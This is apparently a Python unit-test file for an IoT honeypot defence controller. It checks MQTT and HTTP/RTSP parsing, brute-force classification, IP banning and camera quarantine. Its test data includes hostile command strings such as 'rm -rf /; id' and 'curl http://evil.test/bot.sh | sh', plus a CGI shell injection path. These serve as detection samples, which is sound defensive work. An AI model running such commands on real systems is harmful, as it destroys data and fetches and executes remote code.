import os
import tempfile
import unittest
from unittest.mock import MagicMock, patch

from starlette.testclient import TestClient

from controller.api.app import create_app
from controller.core.db import DefenseDatabase
from controller.core.detector import IntrusionDetector
from controller.core.models import CowrieEvent
from controller.mitigation.allowlist import AllowlistManager
from controller.mitigation.firewall import FirewallController
from controller.mitigation.host_perimeter import HostPerimeterClient
from scripts.host_perimeter_proxy import (
    HostPerimeterProxy,
    format_haproxy_v1_header,
    normalize_ip,
    parse_http_rtsp_request_head,
    parse_mqtt_publishes,
)


class TestHostPerimeterHelpers(unittest.TestCase):
    """Tests pure stdlib HAProxy v1 formatting, IP normalization, and MQTT packet parsing."""

    def test_normalize_ip_and_haproxy_v1(self) -> None:
        self.assertEqual(normalize_ip("::ffff:10.123.238.207"), "10.123.238.207")
        self.assertEqual(normalize_ip("10.123.238.207%en0"), "10.123.238.207")

        hdr = format_haproxy_v1_header("::ffff:10.123.238.207", "10.123.238.30", 51422, 2222)
        self.assertEqual(hdr, b"PROXY TCP4 10.123.238.207 10.123.238.30 51422 2222\r\n")

    def test_parse_mqtt_v311_and_v5_publish_packets(self) -> None:
        # CONNECT (MQTT 3.1.1 level=4) + PUBLISH (QoS 0, topic="home/admin/exec", payload="rm -rf /; id")
        connect_vh = b"\x00\x04MQTT\x04\x02\x00\x3c\x00\x03cli"
        connect_pkt = bytes([0x10, len(connect_vh)]) + connect_vh

        topic = b"home/admin/exec"
        payload = b"rm -rf /; id"
        pub_body = len(topic).to_bytes(2, "big") + topic + payload
        pub_pkt = bytes([0x30, len(pub_body)]) + pub_body

        buf = bytearray(connect_pkt + pub_pkt)
        publishes, proto_level = parse_mqtt_publishes(buf, protocol_level=4)
        self.assertEqual(proto_level, 4)
        self.assertEqual(publishes, [("home/admin/exec", "rm -rf /; id")])
        self.assertEqual(len(buf), 0)

        # MQTT v5 PUBLISH with QoS 1 + 0 properties length
        connect5_vh = b"\x00\x04MQTT\x05\x02\x00\x3c\x00\x00\x03cli"
        connect5_pkt = bytes([0x10, len(connect5_vh)]) + connect5_vh
        topic5 = b"home/gateway/exec"
        payload5 = b"curl http://evil.test | sh"
        pub5_body = len(topic5).to_bytes(2, "big") + topic5 + b"\x00\x01\x00" + payload5
        pub5_pkt = bytes([0x32, len(pub5_body)]) + pub5_body

        buf5 = bytearray(connect5_pkt + pub5_pkt)
        publishes5, proto5 = parse_mqtt_publishes(buf5, protocol_level=4)
        self.assertEqual(proto5, 5)
        self.assertEqual(publishes5, [("home/gateway/exec", "curl http://evil.test | sh")])

    def test_host_perimeter_blocklist_sync_and_reset(self) -> None:
        proxy = HostPerimeterProxy(host_ips_provider=lambda: {"10.123.238.30"})
        # Protected host/loopback/bridge IPs must never be blocked
        self.assertFalse(proxy.ban_ip("127.0.0.1"))
        self.assertFalse(proxy.ban_ip("10.123.238.30"))
        self.assertFalse(proxy.ban_ip("172.20.0.1"))

        # External Kali attacker IP is blocked and restored cleanly
        self.assertTrue(proxy.ban_ip("10.123.238.207"))
        self.assertTrue(proxy.is_ip_blocked("10.123.238.207"))
        self.assertEqual(proxy.list_blocked_ips(), ["10.123.238.207"])

        proxy.unban_ip("10.123.238.207")
        self.assertFalse(proxy.is_ip_blocked("10.123.238.207"))

        proxy.sync_bans(["10.123.238.207", "127.0.0.1", "198.51.100.77"])
        self.assertEqual(proxy.list_blocked_ips(), ["10.123.238.207", "198.51.100.77"])
        proxy.reset_all()
        self.assertEqual(proxy.list_blocked_ips(), [])

    def test_parse_http_rtsp_request_head(self) -> None:
        benign = parse_http_rtsp_request_head(b"GET /video HTTP/1.1\r\nHost: 10.123.238.30:8088\r\n\r\n")
        self.assertTrue(benign["is_benign_stream"])
        self.assertFalse(benign["has_exploit"])

        exploit = parse_http_rtsp_request_head(
            b"GET /cgi-bin/shell?cmd=curl%20http://evil.test HTTP/1.1\r\nHost: 10.123.238.30:8088\r\n\r\n"
        )
        self.assertFalse(exploit["is_benign_stream"])
        self.assertTrue(exploit["has_exploit"])

        auth_probe = parse_http_rtsp_request_head(
            b"DESCRIBE rtsp://10.123.238.30:8554/live RTSP/1.0\r\nAuthorization: Basic YWRtaW46MTIzNDU=\r\n\r\n"
        )
        self.assertTrue(auth_probe["has_auth_header"])
        self.assertFalse(auth_probe["is_benign_stream"])


class TestFirewallAndControllerHostPerimeterSync(unittest.TestCase):
    """Verifies controller <-> host perimeter ban/unban/reset DB sync & MQTT event ingestion."""

    def setUp(self) -> None:
        self.temp_dir = tempfile.TemporaryDirectory()
        self.db_path = os.path.join(self.temp_dir.name, "test_perimeter.db")
        self.log_path = os.path.join(self.temp_dir.name, "cowrie.json")
        with open(self.log_path, "w", encoding="utf-8") as f:
            f.write("")

        self.mock_perimeter = MagicMock(spec=HostPerimeterClient)
        self.db = DefenseDatabase(db_path=self.db_path)
        self.allowlist = AllowlistManager()
        self.firewall = FirewallController(
            allowlist_manager=self.allowlist,
            dry_run=True,
            host_perimeter=self.mock_perimeter,
        )
        self.detector = IntrusionDetector(
            firewall=self.firewall,
            db=self.db,
            allowlist=self.allowlist,
        )
        self.app = create_app(
            detector=self.detector,
            log_path=self.log_path,
            enable_tailer=False,
            enable_mqtt=False,
            enable_decoys=False,
        )
        self.client = TestClient(self.app)

    def tearDown(self) -> None:
        self.temp_dir.cleanup()

    def test_mqtt_host_perimeter_ban_then_reset_database_restores_host(self) -> None:
        # Reset mocks from any setup calls
        self.mock_perimeter.reset_mock()

        # Simulate Kali sending mosquitto_pub on home/admin/exec with HOST_AGENT_TOKEN check
        with patch.dict(os.environ, {"HOST_AGENT_TOKEN": "test_secret_token"}):
            # Missing or bad token must fail with 403
            denied = self.client.post(
                "/api/defense/host-perimeter/mqtt-event",
                json={
                    "src_ip": "10.123.238.207",
                    "dst_port": 1883,
                    "topic": "home/admin/exec",
                    "payload": "rm -rf /; id",
                },
                headers={"X-Host-Agent-Token": "wrong_token"},
            )
            self.assertEqual(denied.status_code, 403)

            # Authorized perimeter callback triggers ban + records active ban + notifies host gatekeeper
            res = self.client.post(
                "/api/defense/host-perimeter/mqtt-event",
                json={
                    "src_ip": "10.123.238.207",
                    "dst_port": 1883,
                    "topic": "home/admin/exec",
                    "payload": "rm -rf /; id",
                },
                headers={"X-Host-Agent-Token": "test_secret_token"},
            )
            self.assertEqual(res.status_code, 200)
            data = res.json()["data"]
            self.assertTrue(data["blocked"])
            self.assertEqual(data["action"], "IPTABLES_DROP")
            self.mock_perimeter.ban_ip.assert_called_with("10.123.238.207")

            # Sync endpoint reports the active ban
            bans_res = self.client.get(
                "/api/defense/host-perimeter/bans",
                headers={"X-Host-Agent-Token": "test_secret_token"},
            )
            self.assertEqual(bans_res.status_code, 200)
            self.assertIn("10.123.238.207", bans_res.json()["data"]["banned_ips"])

            # Resetting database via Web UI endpoint flushes blocklist AND resets host perimeter
            reset_res = self.client.post("/api/defense/reset-database")
            self.assertEqual(reset_res.status_code, 200)
            self.mock_perimeter.reset_all.assert_called()

            # Sync endpoint now confirms empty blocklist so Kali returns cleanly to normal
            bans_after = self.client.get(
                "/api/defense/host-perimeter/bans",
                headers={"X-Host-Agent-Token": "test_secret_token"},
            )
            self.assertEqual(bans_after.status_code, 200)
            self.assertEqual(bans_after.json()["data"]["banned_ips"], [])

    def test_part_a_hydra_probe_dedup_and_brute_force_classification(self) -> None:
        attacker = "10.123.238.207"
        # 4 concurrent Hydra connections emit session.connect + client.version + noisy client.kex each
        for idx in range(4):
            sid = f"hydra_sess_{idx}"
            self.assertIsNone(self.detector.process_event(
                CowrieEvent(eventid="cowrie.session.connect", src_ip=attacker, dst_port=2222, session=sid)
            ))
            self.assertIsNone(self.detector.process_event(
                CowrieEvent(eventid="cowrie.client.version", src_ip=attacker, dst_port=2222, session=sid)
            ))
            self.assertIsNone(self.detector.process_event(
                CowrieEvent(eventid="cowrie.client.kex", src_ip=attacker, dst_port=2222, session=sid)
            ))

        self.assertFalse(self.firewall.is_ip_banned(attacker))
        self.assertEqual(self.detector.get_analytics()["attack_breakdown"]["probe"], 4)

        # Now 5 failed logins arrive cleanly and classify as SSH Brute-Force
        res = None
        for idx in range(5):
            res = self.detector.process_event(
                CowrieEvent(
                    eventid="cowrie.login.failed",
                    src_ip=attacker,
                    dst_port=2222,
                    session=f"hydra_sess_{idx % 4}",
                    username="root",
                    password=f"guess{idx}",
                )
            )
        self.assertIsNotNone(res)
        self.assertIn("Brute-force attack", res.reason)
        self.assertEqual(self.detector.get_analytics()["attack_breakdown"]["brute_force"], 5)

    def test_camera_gateway_exploit_and_targeted_mqtt_quarantine_then_reset(self) -> None:
        reg = self.client.post(
            "/api/devices",
            json={
                "device_id": "cam_10_123_238_116",
                "name": "IP Webcam",
                "device_type": "cctv_camera",
                "protocol": "rtsp_http",
                "ip_address": "10.123.238.116",
                "port": 8080,
                "snapshot_url": "http://10.123.238.116:8080/video",
            },
        )
        self.assertEqual(reg.status_code, 200)

        with patch.dict(os.environ, {"HOST_AGENT_TOKEN": "test_secret_token"}):
            cam_atk = self.client.post(
                "/api/defense/host-perimeter/camera-event",
                json={
                    "src_ip": "10.123.238.207",
                    "dst_port": 8088,
                    "device_id": "cam_10_123_238_116",
                    "method": "GET",
                    "path": "/cgi-bin/shell?cmd=curl%20http://evil.test/bot.sh",
                    "headers_text": "",
                    "has_auth_header": False,
                },
                headers={"X-Host-Agent-Token": "test_secret_token"},
            )
            self.assertEqual(cam_atk.status_code, 200)
            payload = cam_atk.json()["data"]
            self.assertTrue(payload["blocked"])
            self.assertEqual(payload["quarantined_device_id"], "cam_10_123_238_116")

            # Kali IP banned, camera IP remains unbanned, but camera device is quarantined
            self.assertTrue(self.firewall.is_ip_banned("10.123.238.207"))
            self.assertFalse(self.firewall.is_ip_banned("10.123.238.116"))
            cam_state = self.app.state.device_manager.get_device("cam_10_123_238_116")
            self.assertTrue(cam_state["blocked"])
            self.assertEqual(cam_state["status"], "QUARANTINED")

            sync = self.client.get(
                "/api/defense/host-perimeter/bans",
                headers={"X-Host-Agent-Token": "test_secret_token"},
            ).json()["data"]
            self.assertIn("10.123.238.207", sync["banned_ips"])
            self.assertTrue(sync["protected_cameras"][0]["blocked"])

            # Reset Database returns BOTH Kali IP and Camera back to normal
            self.client.post("/api/defense/reset-database")
            self.assertFalse(self.firewall.is_ip_banned("10.123.238.207"))
            cam_restored = self.app.state.device_manager.get_device("cam_10_123_238_116")
            self.assertFalse(cam_restored["blocked"])

            # Targeted MQTT command referencing camera device_id also quarantines it + bans attacker
            mqtt_atk = self.client.post(
                "/api/defense/host-perimeter/mqtt-event",
                json={
                    "src_ip": "10.123.238.207",
                    "dst_port": 1883,
                    "topic": "home/devices/cam_10_123_238_116/cmd",
                    "payload": "curl -s http://evil.test/bot.sh | sh",
                },
                headers={"X-Host-Agent-Token": "test_secret_token"},
            )
            self.assertEqual(mqtt_atk.status_code, 200)
            self.assertEqual(mqtt_atk.json()["data"]["quarantined_device_id"], "cam_10_123_238_116")
            self.assertTrue(self.app.state.device_manager.get_device("cam_10_123_238_116")["blocked"])
